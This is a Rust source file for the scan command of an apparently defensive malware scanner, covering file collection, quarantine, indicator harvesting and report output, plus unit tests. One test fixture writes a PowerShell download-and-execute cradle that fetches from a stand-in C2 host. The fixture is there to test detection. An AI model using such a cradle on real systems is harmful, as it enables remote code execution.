//! `wraith scan` — on-demand scanning.

use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Mutex;

use crate::core::fs as cfs;
use crate::core::json::Json;
use crate::core::text;
use crate::core::time;
use crate::core::threadpool;
use crate::intel::IntelDb;
use crate::scan::engine::ScanSummary;
use crate::scan::models::{ScanReport, Verdict};

use super::args::Args;
use super::{CmdResult, Cli, Fail, EXIT_MALICIOUS, EXIT_OK, EXIT_SUSPICIOUS};

const FLAGS: &[&str] = &[
    "all",
    "follow-symlinks",
    "harvest",
    "no-archives",
    "no-heuristics",
    "no-recursive",
    "quarantine",
    "recursive",
    "summary-only",
];
const OPTIONS: &[&str] = &["depth", "exclude", "max-size", "output", "threads"];

pub fn run(cli: &mut Cli, args: &Args) -> CmdResult {
    args.reject_unknown(FLAGS, OPTIONS).map_err(Fail::Usage)?;
    let paths: Vec<PathBuf> = args.rest().iter().map(PathBuf::from).collect();
    if paths.is_empty() {
        return Err(Fail::usage("scan needs at least one path"));
    }
    for p in &paths {
        if !p.exists() {
            return Err(Fail::error(format!("{}: no such file or directory", p.display())));
        }
    }
    let cfg = cli.config();
    // Every option is validated before any work starts, so a bad value is
    // reported even when there turns out to be nothing to scan.
    let workers = args
        .parse_value::<usize>("threads")
        .map_err(Fail::Usage)?
        .filter(|n| *n > 0)
        .unwrap_or(if cfg.scan_threads > 0 { cfg.scan_threads } else { threadpool::default_workers() });
    let mut engine = cli.ctx.engine(&cfg);
    if let Some(mb) = args.parse_value::<u64>("max-size").map_err(Fail::Usage)? {
        engine.options.max_file_size = mb.saturating_mul(1024 * 1024);
    }
    if let Some(d) = args.parse_value::<usize>("depth").map_err(Fail::Usage)? {
        engine.options.max_archive_depth = d;
    }
    if args.has("no-archives") {
        engine.options.scan_archives = false;
    }
    if args.has("no-heuristics") {
        engine.options.heuristics = false;
        engine.options.extract_config = false;
    }

    let recursive = !args.has("no-recursive");
    let mut files = collect(&paths, recursive, args.has("follow-symlinks") || cfg.scan_follow_symlinks);
    let before = files.len();
    let excludes: Vec<String> = args.values("exclude").iter().map(|e| e.to_ascii_lowercase()).collect();
    files.retain(|f| {
        let s = cfs::path_str(f);
        let lower = s.to_ascii_lowercase();
        !cfg.is_excluded(&s)
            && !cfg.is_extension_excluded(&cfs::extension(f).to_ascii_lowercase())
            && !excludes.iter().any(|e| !e.is_empty() && (lower == *e || lower.starts_with(e.as_str())))
    });
    let excluded = before - files.len();
    if files.is_empty() {
        if !cli.quiet {
            cli.say("Nothing to scan.");
        }
        return Ok(EXIT_OK);
    }

    let total = files.len();
    if !cli.quiet && !cli.json {
        cli.say(&format!("Scanning {} with {} thread{}…", text::plural(total as u64, "file"), workers, if workers == 1 { "" } else { "s" }));
    }

    let started = time::now_unix_ms();
    let done = AtomicUsize::new(0);
    let gate = Mutex::new(());
    let step = (total / 20).max(1);
    let show_progress = cli.progress;
    let progress = |_p: &Path| {
        let n = done.fetch_add(1, Ordering::Relaxed) + 1;
        if show_progress && (n % step == 0 || n == total) {
            let _g = gate.lock();
            eprint!("\r  {}/{} files", n, total);
            if n == total {
                eprintln!();
            }
        }
    };
    let mut reports = engine.scan_files(&files, workers, &progress);
    let duration = time::now_unix_ms().saturating_sub(started);
    reports.sort_by(|a, b| b.verdict.cmp(&a.verdict).then(b.score.cmp(&a.score)).then(a.path.cmp(&b.path)));
    let mut summary = ScanSummary::of(&reports);
    summary.duration_ms = duration;

    // Responses.
    let mut quarantined: Vec<(String, String)> = Vec::new();
    if args.has("quarantine") {
        let mut vault = cli.ctx.vault(None)?;
        for r in reports.iter().filter(|r| r.verdict == Verdict::Malicious) {
            let path = Path::new(&r.path);
            if !path.is_file() {
                continue;
            }
            match vault.store(path, r) {
                Ok(id) => quarantined.push((r.path.clone(), id)),
                Err(e) => cli.warn(&format!("cannot quarantine {}: {}", r.path, e)),
            }
        }
    }
    let mut harvested = 0usize;
    if args.has("harvest") {
        let mut db = cli.ctx.intel();
        for r in reports.iter().filter(|r| r.verdict == Verdict::Malicious) {
            for ind in IntelDb::harvest(r, "scan") {
                if db.add(ind) {
                    harvested += 1;
                }
            }
        }
        if harvested > 0 {
            db.save(&cli.ctx.intel_path).map_err(|e| Fail::error(format!("cannot save the intel database: {}", e)))?;
        }
    }

    if let Some(out) = args.value("output") {
        let doc = json_report(&reports, &summary, true, &quarantined, harvested);
        cfs::write_atomic(Path::new(out), doc.to_string_pretty().as_bytes())
            .map_err(|e| Fail::error(format!("cannot write {}: {}", out, e)))?;
    }

    if cli.json {
        let doc = json_report(&reports, &summary, args.has("all"), &quarantined, harvested);
        cli.emit_json(&doc);
    } else if !args.has("summary-only") {
        let verbose = cli.verbose;
        let show_all = args.has("all");
        let mut shown = 0;
        for r in &reports {
            if r.verdict == Verdict::Clean && !show_all {
                continue;
            }
            describe(cli, r, verbose);
            shown += 1;
        }
        if shown == 0 && !cli.quiet {
            let ok = cli.style.green("No threats found.");
            cli.say(&ok);
        }
    }
    if !cli.json && !cli.quiet {
        let mut line = format!(
            "Scanned {} ({}) in {}: {} malicious, {} suspicious, {} clean",
            text::plural(summary.files as u64, "file"),
            text::format_bytes(summary.bytes),
            time::format_duration(summary.duration_ms),
            summary.malicious,
            summary.suspicious,
            summary.clean
        );
        if summary.errors > 0 {
            line.push_str(&format!(", {} error{}", summary.errors, if summary.errors == 1 { "" } else { "s" }));
        }
        if excluded > 0 {
            line.push_str(&format!(", {} excluded", excluded));
        }
        cli.say(&line);
        for (path, id) in &quarantined {
            cli.say(&format!("  quarantined {} as {}", path, id));
        }
        if harvested > 0 {
            cli.say(&format!("  added {} indicator{} to the intel database", harvested, if harvested == 1 { "" } else { "s" }));
        }
    }

    Ok(if summary.malicious > 0 {
        EXIT_MALICIOUS
    } else if summary.suspicious > 0 {
        EXIT_SUSPICIOUS
    } else {
        EXIT_OK
    })
}

/// Expand the paths into files, honouring recursion and symlink settings.
fn collect(paths: &[PathBuf], recursive: bool, follow_symlinks: bool) -> Vec<PathBuf> {
    if recursive {
        let opts = cfs::WalkOptions { follow_symlinks, ..cfs::WalkOptions::default() };
        return crate::scan::engine::collect_files(paths, &opts);
    }
    let mut out = Vec::new();
    for p in paths {
        match std::fs::metadata(p) {
            Ok(m) if m.is_dir() => {
                for f in cfs::list_dir(p) {
                    if f.is_file() {
                        out.push(f);
                    }
                }
            }
            Ok(m) if m.is_file() => out.push(p.clone()),
            _ => {}
        }
    }
    out.sort();
    out.dedup();
    out
}

fn json_report(reports: &[ScanReport], summary: &ScanSummary, all: bool, quarantined: &[(String, String)], harvested: usize) -> Json {
    let list: Vec<Json> = reports
        .iter()
        .filter(|r| all || r.verdict != Verdict::Clean)
        .map(|r| r.to_json())
        .collect();
    Json::obj(vec![
        ("product", Json::str(crate::PRODUCT)),
        ("version", Json::str(crate::VERSION)),
        ("summary", summary.to_json()),
        (
            "quarantined",
            Json::Arr(
                quarantined
                    .iter()
                    .map(|(p, id)| Json::obj(vec![("path", Json::str(p.clone())), ("id", Json::str(id.clone()))]))
                    .collect(),
            ),
        ),
        ("harvested", Json::from(harvested as u64)),
        ("reports", Json::Arr(list)),
    ])
}

/// The human-readable form of one report.
fn describe(cli: &mut Cli, r: &ScanReport, verbose: bool) {
    let style = cli.style;
    let head = format!("{}  {}", style.verdict(r.verdict), style.bold(&r.summary()));
    cli.say(&format!("{}  {}", head, style.dim(&format!("score {}", r.score))));
    cli.say(&format!("    {}", r.path));
    if let Some(why) = &r.skipped {
        cli.say(&format!("    skipped: {}", why));
    }
    for e in &r.errors {
        cli.say(&format!("    {}", style.yellow(e)));
    }
    if !r.file_type.is_empty() || r.size > 0 {
        cli.say(&format!(
            "    {}",
            style.dim(&format!("{} · {} · sha256 {}", r.file_type, text::format_bytes(r.size), short_hash(&r.sha256)))
        ));
    }
    let limit = if verbose { usize::MAX } else { 8 };
    for f in r.findings.iter().take(limit) {
        let mitre = if f.mitre.is_empty() { String::new() } else { format!("  [{}]", f.mitre.join(", ")) };
        cli.say(&format!(
            "    {}  {}  {}{}",
            style.severity(f.severity),
            style.cyan(&f.id),
            f.title,
            style.dim(&format!("  +{}{}", f.score, mitre))
        ));
        if verbose && !f.description.is_empty() {
            cli.say(&format!("        {}", style.dim(&f.description)));
        }
        for e in f.evidence.iter().take(if verbose { 8 } else { 2 }) {
            cli.say(&format!("        · {}", e));
        }
    }
    if r.findings.len() > limit {
        cli.say(&format!("    … and {} more finding{}", r.findings.len() - limit, if r.findings.len() - limit == 1 { "" } else { "s" }));
    }
    if let Some(c) = &r.config {
        cli.say(&format!(
            "    {} {} configuration ({}% confidence, {})",
            style.bold("Extracted"),
            c.family,
            c.confidence,
            c.method
        ));
        let n = if verbose { usize::MAX } else { 6 };
        for (k, v) in c.fields.iter().take(n) {
            cli.say(&format!("        {}: {}", k, super::fmt::clip(v, 96)));
        }
    }
    let iocs = r.all_iocs();
    if !iocs.is_empty() {
        let n = if verbose { usize::MAX } else { 6 };
        let list: Vec<String> = iocs.iter().take(n).map(|i| format!("{} ({})", i.value, i.kind.as_str())).collect();
        cli.say(&format!("    Indicators: {}", list.join(", ")));
        if iocs.len() > n {
            cli.say(&format!("    … and {} more indicator{}", iocs.len() - n, if iocs.len() - n == 1 { "" } else { "s" }));
        }
    }
    if !r.members.is_empty() {
        cli.say(&format!("    {} archive member{} with findings:", r.members.len(), if r.members.len() == 1 { "" } else { "s" }));
        for m in r.members.iter().take(if verbose { usize::MAX } else { 5 }) {
            cli.say(&format!("        {}  {}  {}", style.verdict(m.verdict), m.summary(), m.path));
        }
    }
    cli.say("");
}

fn short_hash(h: &str) -> &str {
    if h.len() > 16 {
        &h[..16]
    } else {
        h
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::cli::Context;
    use crate::core::json::Json;
    use crate::intel::Indicator;

    fn temp(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("wraith-scan-{}-{}", tag, crate::core::rng::hex_id(6)));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn run(ctx: Context, argv: &[&str]) -> (i32, String, String) {
        let mut out: Vec<u8> = Vec::new();
        let mut err: Vec<u8> = Vec::new();
        let code = {
            let mut cli = Cli::new(ctx, &mut out, &mut err);
            let args = Args::parse(argv.iter().map(|s| s.to_string())).unwrap();
            cli.dispatch(&args)
        };
        (code, String::from_utf8_lossy(&out).into_owned(), String::from_utf8_lossy(&err).into_owned())
    }

    fn sample_tree(dir: &Path) {
        std::fs::create_dir_all(dir.join("sub")).unwrap();
        std::fs::write(dir.join("clean.txt"), b"just some harmless text\n").unwrap();
        std::fs::write(dir.join("sub").join("eicar.com"), crate::selftest::eicar()).unwrap();
    }

    #[test]
    fn clean_directory_exits_zero() {
        let dir = temp("clean");
        std::fs::write(dir.join("a.txt"), b"hello\n").unwrap();
        let (code, out, _) = run(Context::from_data_dir(&dir.join("data")), &["scan", dir.to_str().unwrap()]);
        assert_eq!(code, EXIT_OK);
        assert!(out.contains("No threats found."));
        assert!(out.contains("1 clean"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn detections_set_the_exit_code_and_are_listed() {
        let dir = temp("detect");
        sample_tree(&dir);
        let (code, out, _) = run(Context::from_data_dir(&dir.join("data")), &["scan", dir.to_str().unwrap()]);
        assert_eq!(code, EXIT_MALICIOUS);
        assert!(out.contains("MALICIOUS"));
        assert!(out.contains("Wraith.SIG.EICAR"));
        assert!(out.contains("eicar.com"));
        assert!(!out.contains("clean.txt"));
        assert!(out.contains("1 malicious"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn json_output_is_machine_readable() {
        let dir = temp("json");
        sample_tree(&dir);
        let (code, out, _) = run(Context::from_data_dir(&dir.join("data")), &["scan", "--json", dir.to_str().unwrap()]);
        assert_eq!(code, EXIT_MALICIOUS);
        let j = Json::parse(&out).expect("valid JSON");
        assert_eq!(j.get_str("product"), Some("Wraith"));
        assert_eq!(j.get("summary").unwrap().get_u64("malicious"), Some(1));
        let reports = j.get_array("reports").unwrap();
        assert_eq!(reports.len(), 1);
        assert_eq!(reports[0].get_str("verdict"), Some("malicious"));
        assert!(reports[0].get_str("sha256").unwrap().starts_with("275a021b"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn all_lists_clean_files_too() {
        let dir = temp("all");
        sample_tree(&dir);
        let (_, out, _) = run(Context::from_data_dir(&dir.join("data")), &["scan", "--all", "--json", dir.to_str().unwrap()]);
        let j = Json::parse(&out).unwrap();
        assert_eq!(j.get_array("reports").unwrap().len(), 2);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn no_recursive_stays_in_the_top_directory() {
        let dir = temp("flat");
        sample_tree(&dir);
        let (code, _, _) = run(Context::from_data_dir(&dir.join("data")), &["scan", "--no-recursive", dir.to_str().unwrap()]);
        assert_eq!(code, EXIT_OK);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn exclusions_and_limits_are_honoured() {
        let dir = temp("exclude");
        sample_tree(&dir);
        let target = dir.join("sub").join("eicar.com");
        let (code, out, _) = run(
            Context::from_data_dir(&dir.join("data")),
            &["scan", "--exclude", target.to_str().unwrap(), "--summary-only", dir.to_str().unwrap()],
        );
        assert_eq!(code, EXIT_OK);
        assert!(out.contains("1 excluded"));
        assert!(!out.contains("MALICIOUS"));

        let (code, _, _) = run(Context::from_data_dir(&dir.join("data")), &["scan", "--max-size", "0", dir.to_str().unwrap()]);
        assert_eq!(code, EXIT_OK);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn quarantine_moves_the_file_into_the_vault() {
        let dir = temp("quarantine");
        sample_tree(&dir);
        let ctx = Context::from_data_dir(&dir.join("data"));
        let (code, out, _) = run(ctx.clone(), &["scan", "--quarantine", dir.to_str().unwrap()]);
        assert_eq!(code, EXIT_MALICIOUS);
        assert!(out.contains("quarantined"));
        assert!(!dir.join("sub").join("eicar.com").exists());
        let vault = ctx.vault(None).unwrap();
        assert_eq!(vault.len(), 1);
        assert_eq!(vault.list()[0].detection.as_deref(), Some("Wraith.SIG.EICAR"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn harvest_stores_indicators() {
        let dir = temp("harvest");
        std::fs::write(dir.join("stage.ps1"), b"$u='http://c2.example.test/a.ps1'; IEX (New-Object Net.WebClient).DownloadString($u)").unwrap();
        let ctx = Context::from_data_dir(&dir.join("data"));
        let (code, _, _) = run(ctx.clone(), &["scan", "--harvest", dir.to_str().unwrap()]);
        assert_eq!(code, EXIT_MALICIOUS);
        let db = ctx.intel();
        assert!(db.indicators.iter().any(|i: &Indicator| i.value.contains("c2.example.test")), "{:?}", db.indicators);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn output_file_holds_every_report() {
        let dir = temp("outfile");
        sample_tree(&dir);
        let report = dir.join("report.json");
        let (_, _, _) = run(
            Context::from_data_dir(&dir.join("data")),
            &["scan", "--quiet", "--output", report.to_str().unwrap(), dir.to_str().unwrap()],
        );
        let j = Json::parse(&std::fs::read_to_string(&report).unwrap()).unwrap();
        assert_eq!(j.get_array("reports").unwrap().len(), 2);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn bad_options_are_usage_errors() {
        let dir = temp("bad");
        let ctx = Context::from_data_dir(&dir);
        let (code, _, err) = run(ctx.clone(), &["scan", "--threads", "many", dir.to_str().unwrap()]);
        assert_eq!(code, super::super::EXIT_USAGE);
        assert!(err.contains("--threads"));
        let (code, _, err) = run(ctx, &["scan", "--frob", dir.to_str().unwrap()]);
        assert_eq!(code, super::super::EXIT_USAGE);
        assert!(err.contains("--frob"));
        let _ = std::fs::remove_dir_all(&dir);
    }
}
